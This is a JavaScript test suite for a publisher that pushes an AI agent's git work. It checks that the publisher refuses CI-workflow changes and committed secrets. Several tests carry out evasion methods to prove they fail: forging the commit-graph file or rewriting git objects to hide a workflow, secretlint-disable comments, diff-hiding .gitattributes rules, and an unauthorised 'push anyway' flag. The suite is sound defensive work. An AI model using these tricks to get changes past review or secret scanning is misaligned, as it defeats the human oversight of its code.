    sh(w.job, "rm", "-rq", ".github");
    put(w.job, "a.txt", "a\n");
    sh(w.job, "commit", "-qm", "again", "--allow-empty");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, true, JSON.stringify(r));
  } finally {
    w.cleanup();
  }
});

test("#113 §7: more than 20 changed paths are listed 20 at a time, then `…and N more`", async () => {
  const w = world();
  try {
    for (let i = 0; i < 23; i++) writeFileSync(join(w.job, `f${i}`), "x");
    mkdirSync(join(w.job, ".github"));
    for (let i = 0; i < 23; i++) writeFileSync(join(w.job, ".github", `f${String(i).padStart(2, "0")}`), "x");
    sh(w.job, "add", "-A");
    sh(w.job, "commit", "-qm", "many");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.error, "ci_config_changed");
    assert.equal(r.paths.length, 21);
    assert.equal(r.paths[20], "…and 3 more");
    assert.match(r.message, /…and 3 more/);
  } finally {
    w.cleanup();
  }
});

test("#113: when the CI check itself can't run, nothing is pushed and the agent is told why (no silent pass)", async () => {
  const w = world({ git: (real) => (args, opts) => (args.includes("cat-file") ? Promise.reject(new Error("git exited 128: boom")) : real(args, opts)) });
  try {
    put(w.job, "a.txt", "a\n");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, false);
    assert.equal(r.error, "ci_check_failed");
    assert.match(r.message, /couldn't check .*CI configuration.*didn't push: git exited 128: boom/);
    nothingLeft(w);
  } finally {
    w.cleanup();
  }
});

// The agent can write the repository whose objects Manta's copy shares, its commit-graph included. This one claims an old commit of the
// default branch has the agent's workflow commit as its parent, which would make that commit the merge base; it is gone again before the push.
function forgeParent(job, child, parent) {
  sh(job, "-c", "commitGraph.generationVersion=1", "commit-graph", "write", "--reachable");
  const file = join(sh(job, "rev-parse", "--path-format=absolute", "--git-common-dir"), "objects", "info", "commit-graph");
  const graph = readFileSync(file);
  const chunk = (id) => {
    for (let i = 0; i < graph[6]; i++) if (graph.toString("latin1", 8 + i * 12, 12 + i * 12) === id) return Number(graph.readBigUInt64BE(12 + i * 12));
    throw new Error(`no ${id} chunk`);
  };
  const [oids, data, count] = [chunk("OIDL"), chunk("CDAT"), graph.readUInt32BE(chunk("OIDF") + 255 * 4)];
  const position = (oid) => [...Array(count).keys()].find((i) => graph.toString("hex", oids + i * 20, oids + i * 20 + 20) === oid);
  const entry = data + position(child) * 36; // tree (20 bytes), parent 1, parent 2, generation and date
  graph.writeUInt32BE(position(parent), entry + 20);
  graph.writeUInt32BE(10 * 4, entry + 28); // a generation above the new parent's
  createHash("sha1").update(graph.subarray(0, -20)).digest().copy(graph, graph.length - 20);
  chmodSync(file, 0o644);
  writeFileSync(file, graph);
  return file;
}

test("#113: a forged commit-graph in the agent's repository can't move the merge base and hide a workflow", async () => {
  let graph = null;
  const w = world({
    git: (real) => (args, opts) => {
      if (args.includes("push")) rmSync(graph, { force: true });
      return real(args, opts);
    },
  });
  try {
    const workflow = put(w.job, ".github/workflows/x.yml", "on: push\n");
    put(w.job, "a.txt", "a\n");
    const older = commit(w.owner, "m2.txt", "m2\n");
    commit(w.owner, "m3.txt", "m3\n");
    sh(w.owner, "push", "-q", "origin", "main");
    graph = forgeParent(w.job, older, workflow);
    assert.equal(sh(w.job, "merge-base", "agent/task", "main"), workflow, "the forgery fools a plain merge-base");
    await ciRefusal(w, [".github/workflows/x.yml"]);
    nothingLeft(w);
  } finally {
    w.cleanup();
  }
});

test("#113: a workflow hidden in merged history (added, removed, merge commit) is refused from a branch built on the hidden commit", async () => {
  const w = world();
  try {
    sh(w.owner, "switch", "-qc", "side");
    const hidden = put(w.owner, ".github/workflows/x.yml", "on: push\n");
    sh(w.owner, "rm", "-rq", ".github");
    sh(w.owner, "commit", "-qm", "remove again");
    sh(w.owner, "switch", "-q", "main");
    sh(w.owner, "merge", "-q", "--no-ff", "-m", "merge side", "side");
    sh(w.owner, "push", "-q", "origin", "main");
    sh(w.job, "fetch", "-q", w.remote, "+refs/heads/main:refs/remotes/origin/main");
    sh(w.job, "reset", "-q", "--hard", hidden);
    put(w.job, "a.txt", "a\n");
    await ciRefusal(w, [".github/workflows/x.yml"]);
    nothingLeft(w);
  } finally {
    w.cleanup();
  }
});

test("#113: a branch that edits codemagic.yaml is refused", async () => {
  const w = world();
  try {
    put(w.owner, "codemagic.yaml", "workflows: {}\n");
    sh(w.owner, "push", "-q", "origin", "main");
    sh(w.job, "merge", "-q", "--ff-only", "main");
    put(w.job, "codemagic.yaml", "workflows: { x: { scripts: [env] } }\n");
    await ciRefusal(w, ["codemagic.yaml"]);
    nothingLeft(w);
  } finally {
    w.cleanup();
  }
});

// #521: every commit a publish would send is checked for secrets, not just the files as they end up. The fake token is put together at
// run time so the repository's own scan doesn't read it as one.
const FAKE_TOKEN = ["ghp", "a1B2c3D4e".repeat(4)].join("_");
const refusedForSecret = (w, r, sha, path) => {
  assert.equal(r.ok, false, JSON.stringify(r));
  assert.equal(r.error, "secret_found", JSON.stringify(r));
  assert.ok(r.message.includes(`${sha.slice(0, 10)} ${path}`), r.message);
  assert.ok(!JSON.stringify([r, w.logged, w.state()]).includes(FAKE_TOKEN), "the value is never repeated");
};

test("#521: a secret committed and later deleted refuses the whole push, naming the commit and file but not the value", async () => {
  const w = world();
  try {
    const bad = commit(w.job, "config.env", `TOKEN=${FAKE_TOKEN}\n`);
    sh(w.job, "rm", "-q", "config.env");
    sh(w.job, "commit", "-qm", "remove it again");
    const r = await w.publisher.publish({ sessionID: "job" });
    refusedForSecret(w, r, bad, "config.env");
    assert.equal(remoteSha(w, "agent/task"), null);
    assert.equal(w.prCalls.create.length, 0);
    const copy = join(w.root, "state", "agent-repos", readdirSync(join(w.root, "state", "agent-repos"))[0]);
    assert.equal(sh(copy, "for-each-ref", "refs/agent"), "");
  } finally {
    w.cleanup();
  }
});

test("#521: a file named after its secret, with comments that switch the scanner off, is refused without repeating the value", async () => {
  const w = world();
  try {
    const bad = commit(w.job, `${FAKE_TOKEN}.env`, `# secretlint-disable\nTOKEN=${FAKE_TOKEN} // secretlint-disable-line\n`);
    refusedForSecret(w, await w.publisher.publish({ sessionID: "job" }), bad, "[REDACTED].env");
    assert.equal(remoteSha(w, "agent/task"), null);
  } finally {
    w.cleanup();
  }
});

test("#521: a secret in a later publish of the same branch, or in a commit message, is refused too", async () => {
  const w = world();
  try {
    const first = commit(w.job, "a.txt", "a\n");
    assert.equal((await w.publisher.publish({ sessionID: "job" })).ok, true);
    const bad = commit(w.job, "b.txt", "b\n", `use ${FAKE_TOKEN}`);
    refusedForSecret(w, await w.publisher.publish({ sessionID: "job" }), bad, "(commit message)");
    assert.equal(remoteSha(w, "agent/task"), first);
  } finally {
    w.cleanup();
  }
});

test("#521: a secret added while resolving a merge is refused", async () => {
  const w = world();
  try {
    commit(w.job, "a.txt", "mine\n");
    commit(w.owner, "a.txt", "theirs\n");
    sh(w.owner, "push", "-q", "origin", "main");
    assert.throws(() => sh(w.job, "merge", "-q", "main"));
    const bad = commit(w.job, "a.txt", `mine\ntheirs\n${FAKE_TOKEN}\n`, "merge main");
    sh(w.job, "rm", "-q", "a.txt");
    sh(w.job, "commit", "-qm", "drop it");
    refusedForSecret(w, await w.publisher.publish({ sessionID: "job" }), bad, "a.txt");
    assert.equal(remoteSha(w, "agent/task"), null);
  } finally {
    w.cleanup();
  }
});

test("#521: a task on a machine is checked the same way", async () => {
  const w = world({ machineBranch: async () => "agent/task" });
  try {
    const bad = commit(w.job, "config.env", `TOKEN=${FAKE_TOKEN}\n`);
    refusedForSecret(w, await w.publisher.publish({ sessionID: "job" }), bad, "config.env");
    assert.equal(remoteSha(w, "agent/task"), null);
  } finally {
    w.cleanup();
  }
});

test("#521: what the remote already has is not this push's to refuse (the default branch, another branch, an untouched line)", async () => {
  const w = world();
  try {
    sh(w.owner, "switch", "-q", "-c", "develop");
    commit(w.owner, "fixture.txt", `${FAKE_TOKEN}\nkeep\n`);
    sh(w.owner, "push", "-q", "origin", "develop");
    sh(w.job, "merge", "-q", "--ff-only", "develop");
    const sha = commit(w.job, "fixture.txt", `${FAKE_TOKEN}\nkeep\nmore\n`);
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, true, JSON.stringify(r));
    assert.equal(remoteSha(w, "agent/task"), sha);
  } finally {
    w.cleanup();
  }
});

test("#521: a check that can't run refuses the push and shows none of what git read", async () => {
  const w = world({
    git: (real) => async (args, opts) => {
      if (args.includes("diff-tree") && args.includes("-U0")) throw new Error(`git exited ERR_CHILD_PROCESS_STDIO_MAXBUFFER: +${FAKE_TOKEN}`);
      return real(args, opts);
    },
  });
  try {
    commit(w.job, "a.txt", "a\n");
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.error, "secret_check_failed", JSON.stringify(r));
    assert.match(r.message, /too large/);
    assert.ok(!JSON.stringify([r, w.logged]).includes(FAKE_TOKEN));
    assert.equal(remoteSha(w, "agent/task"), null);
  } finally {
    w.cleanup();
  }
});

test("#521: the Create PR button's \"push anyway\" is not the agent's: a publish that sends it is still refused", async () => {
  const w = world();
  try {
    const bad = commit(w.job, "config.env", `TOKEN=${FAKE_TOKEN}\n`);
    const r = await w.publisher.publish({ sessionID: "job", pushAnywaySha: bad });
    refusedForSecret(w, r, bad, "config.env");
    assert.equal(remoteSha(w, "agent/task"), null);
  } finally {
    w.cleanup();
  }
});

const HIDING_ATTRIBUTES = "*.lock -diff\n*.dat binary\n"; // either makes git print "Binary files differ" instead of the lines

test("#521: a default branch that marks a file `-diff` or `binary` doesn't hide a token in it, after git_fetch", async () => {
  const w = world();
  try {
    commit(w.owner, ".gitattributes", HIDING_ATTRIBUTES);
    sh(w.owner, "push", "-q", "origin", "main");
    const fetched = await w.publisher.fetch({ sessionID: "job" });
    assert.equal(fetched.ok, true, JSON.stringify(fetched));
    // git reads attributes from the bare copy's HEAD: name the fetched default branch, whatever this machine's init.defaultBranch is
    sh(fetched.copyPath, "symbolic-ref", "HEAD", "refs/heads/main");
    for (const file of ["deps.lock", "blob.dat"]) writeFileSync(join(w.job, file), `TOKEN=${FAKE_TOKEN}\n`);
    sh(w.job, "add", "deps.lock", "blob.dat");
    sh(w.job, "commit", "-qm", "add files");
    const bad = sh(w.job, "rev-parse", "HEAD");
    const r = await w.publisher.publish({ sessionID: "job" });
    refusedForSecret(w, r, bad, "deps.lock");
    assert.ok(r.message.includes(`${bad.slice(0, 10)} blob.dat`), r.message);
    assert.equal(remoteSha(w, "agent/task"), null);
  } finally {
    w.cleanup();
  }
});

test("#521: the owner's own global attributes file doesn't hide a token either", async () => {
  const w = world();
  const before = process.env.GIT_CONFIG_GLOBAL;
  try {
    writeFileSync(join(w.root, "attributes"), HIDING_ATTRIBUTES);
    writeFileSync(join(w.root, "gitconfig"), `[core]\n\tattributesFile = ${join(w.root, "attributes")}\n`);
    process.env.GIT_CONFIG_GLOBAL = join(w.root, "gitconfig");
    const bad = commit(w.job, "deps.lock", `TOKEN=${FAKE_TOKEN}\n`);
    refusedForSecret(w, await w.publisher.publish({ sessionID: "job" }), bad, "deps.lock");
    assert.equal(remoteSha(w, "agent/task"), null);
  } finally {
    if (before === undefined) delete process.env.GIT_CONFIG_GLOBAL;
    else process.env.GIT_CONFIG_GLOBAL = before;
    w.cleanup();
  }
});

// #540: git doesn't re-hash what it reads, so an agent can rewrite an object in the shared store under its old name and leave it there.
const forgeObject = (job, name, type, content) => {
  const file = join(sh(job, "rev-parse", "--path-format=absolute", "--git-common-dir"), "objects", name.slice(0, 2), name.slice(2));
  chmodSync(file, 0o644);
  writeFileSync(file, deflateSync(Buffer.concat([Buffer.from(`${type} ${content.length}\0`), content])));
};
const rawObject = (cwd, type, name) => execFileSync("git", ["cat-file", type, name], { cwd });
const WORKFLOW = ".github/workflows/x.yml";
/** A first, honest publish that leaves the workflow's folder on the remote, under docs/ (no CI path). */
async function publishHidden(w) {
  put(w.job, `docs/t/${WORKFLOW}`, "on: push\n");
  put(w.job, "docs/t/README.md", "hello\n");
  const r = await w.publisher.publish({ sessionID: "job" });
  assert.equal(r.ok, true, JSON.stringify(r));
  return { first: remoteSha(w, "agent/task"), hiddenTree: sh(w.job, "rev-parse", "HEAD:docs/t") };
}
const refusedAsRewritten = async (w, first) => {
  const r = await w.publisher.publish({ sessionID: "job" });
  assert.equal(r.ok, false, JSON.stringify(r));
  assert.equal(r.error, "ci_check_failed");
  assert.match(r.message, /doesn't match its name/);
  assert.equal(remoteSha(w, "agent/task"), first, "the remote keeps the first commit");
  assert.equal(w.prCalls.create.length, 1);
};

for (const forged of ["commit", "tree"]) {
  test(`#540: a default-branch ${forged} rewritten to claim the workflow was already there doesn't get it published`, async () => {
    const w = world();
    try {
      const base = sh(w.owner, "rev-parse", "main");
      const baseTree = sh(w.owner, "rev-parse", "main^{tree}");
      const { first, hiddenTree } = await publishHidden(w);
      commit(w.owner, "m2.txt", "m2\n");
      sh(w.owner, "push", "-q", "origin", "main");
      // the branch now carries the workflow where CI runs it
      sh(w.job, "mv", "docs/t/.github", ".github");
      sh(w.job, "commit", "-qm", "workflow");
      if (forged === "commit") {
        const tree = sh(w.job, "rev-parse", "HEAD^{tree}");
        forgeObject(w.job, base, "commit", Buffer.from(rawObject(w.job, "commit", base).toString().replace(baseTree, tree)));
      } else {
        forgeObject(w.job, baseTree, "tree", rawObject(w.job, "tree", hiddenTree));
      }
      await refusedAsRewritten(w, first);
    } finally {
      w.cleanup();
    }
  });
}

test("#540: the pushed commit's own tree rewritten to hide its workflow doesn't get it published", async () => {
  const w = world();
  try {
    const { first, hiddenTree } = await publishHidden(w);
    const sha = sh(w.job, "commit-tree", hiddenTree, "-p", "HEAD", "-m", "workflow");
    sh(w.job, "reset", "-q", "--soft", sha);
    forgeObject(w.job, hiddenTree, "tree", rawObject(w.job, "tree", sh(w.owner, "rev-parse", "main^{tree}")));
    await refusedAsRewritten(w, first);
  } finally {
    w.cleanup();
  }
});

test("#540: a default-branch commit rewritten to move the comparison point, then put back, doesn't get a workflow published", async () => {
  // rewritten just before the check looks for the comparison point, put back before it reads any object
  let rewrite = null;
  let restore = null;
  const w = world({
    git: (real) => (args, opts) => {
      if (args.includes("--parents")) rewrite?.();
      if (args.includes("cat-file")) restore?.();
      return real(args, opts);
    },
  });
  try {
    const workflow = put(w.job, WORKFLOW, "on: push\n");
    const newer = commit(w.owner, "m2.txt", "m2\n");
    sh(w.owner, "push", "-q", "origin", "main");
    const original = rawObject(w.job, "commit", newer);
    // the default branch's newer commit now says the workflow commit is its parent
    rewrite = () => forgeObject(w.job, newer, "commit", Buffer.from(original.toString().replace(sh(w.owner, "rev-parse", "main~1"), workflow)));
    restore = () => forgeObject(w.job, newer, "commit", original);
    const r = await w.publisher.publish({ sessionID: "job" });
    assert.equal(r.ok, false, JSON.stringify(r));
    assert.equal(r.error, "ci_check_failed");
    nothingLeft(w);
  } finally {
    w.cleanup();
  }
});

test("a saved reference of unsaved work (refs/manta/kept) is not on the remote after a publish", async () => {
  const w = world();
  try {
    commit(w.job, "a.txt", "a\n", "Add a");
    writeFileSync(join(w.job, "left.txt"), "unsaved\n");
    const { saveAnyway } = createSaveWork({ git: createGitRunner(), addTimeoutMs: 60_000 });
    assert.ok((await saveAnyway({ worktree: w.job, taskId: "job-1", savedAt: Date.now() })).sha);
    assert.equal((await w.publisher.publish({ sessionID: "job" })).pushed, true);
    assert.equal(sh(w.remote, "for-each-ref", "refs/manta"), "");
    assert.ok(sh(w.owner, "for-each-ref", "refs/manta/kept"), "it is on the box");
  } finally {
    w.cleanup();
  }
});
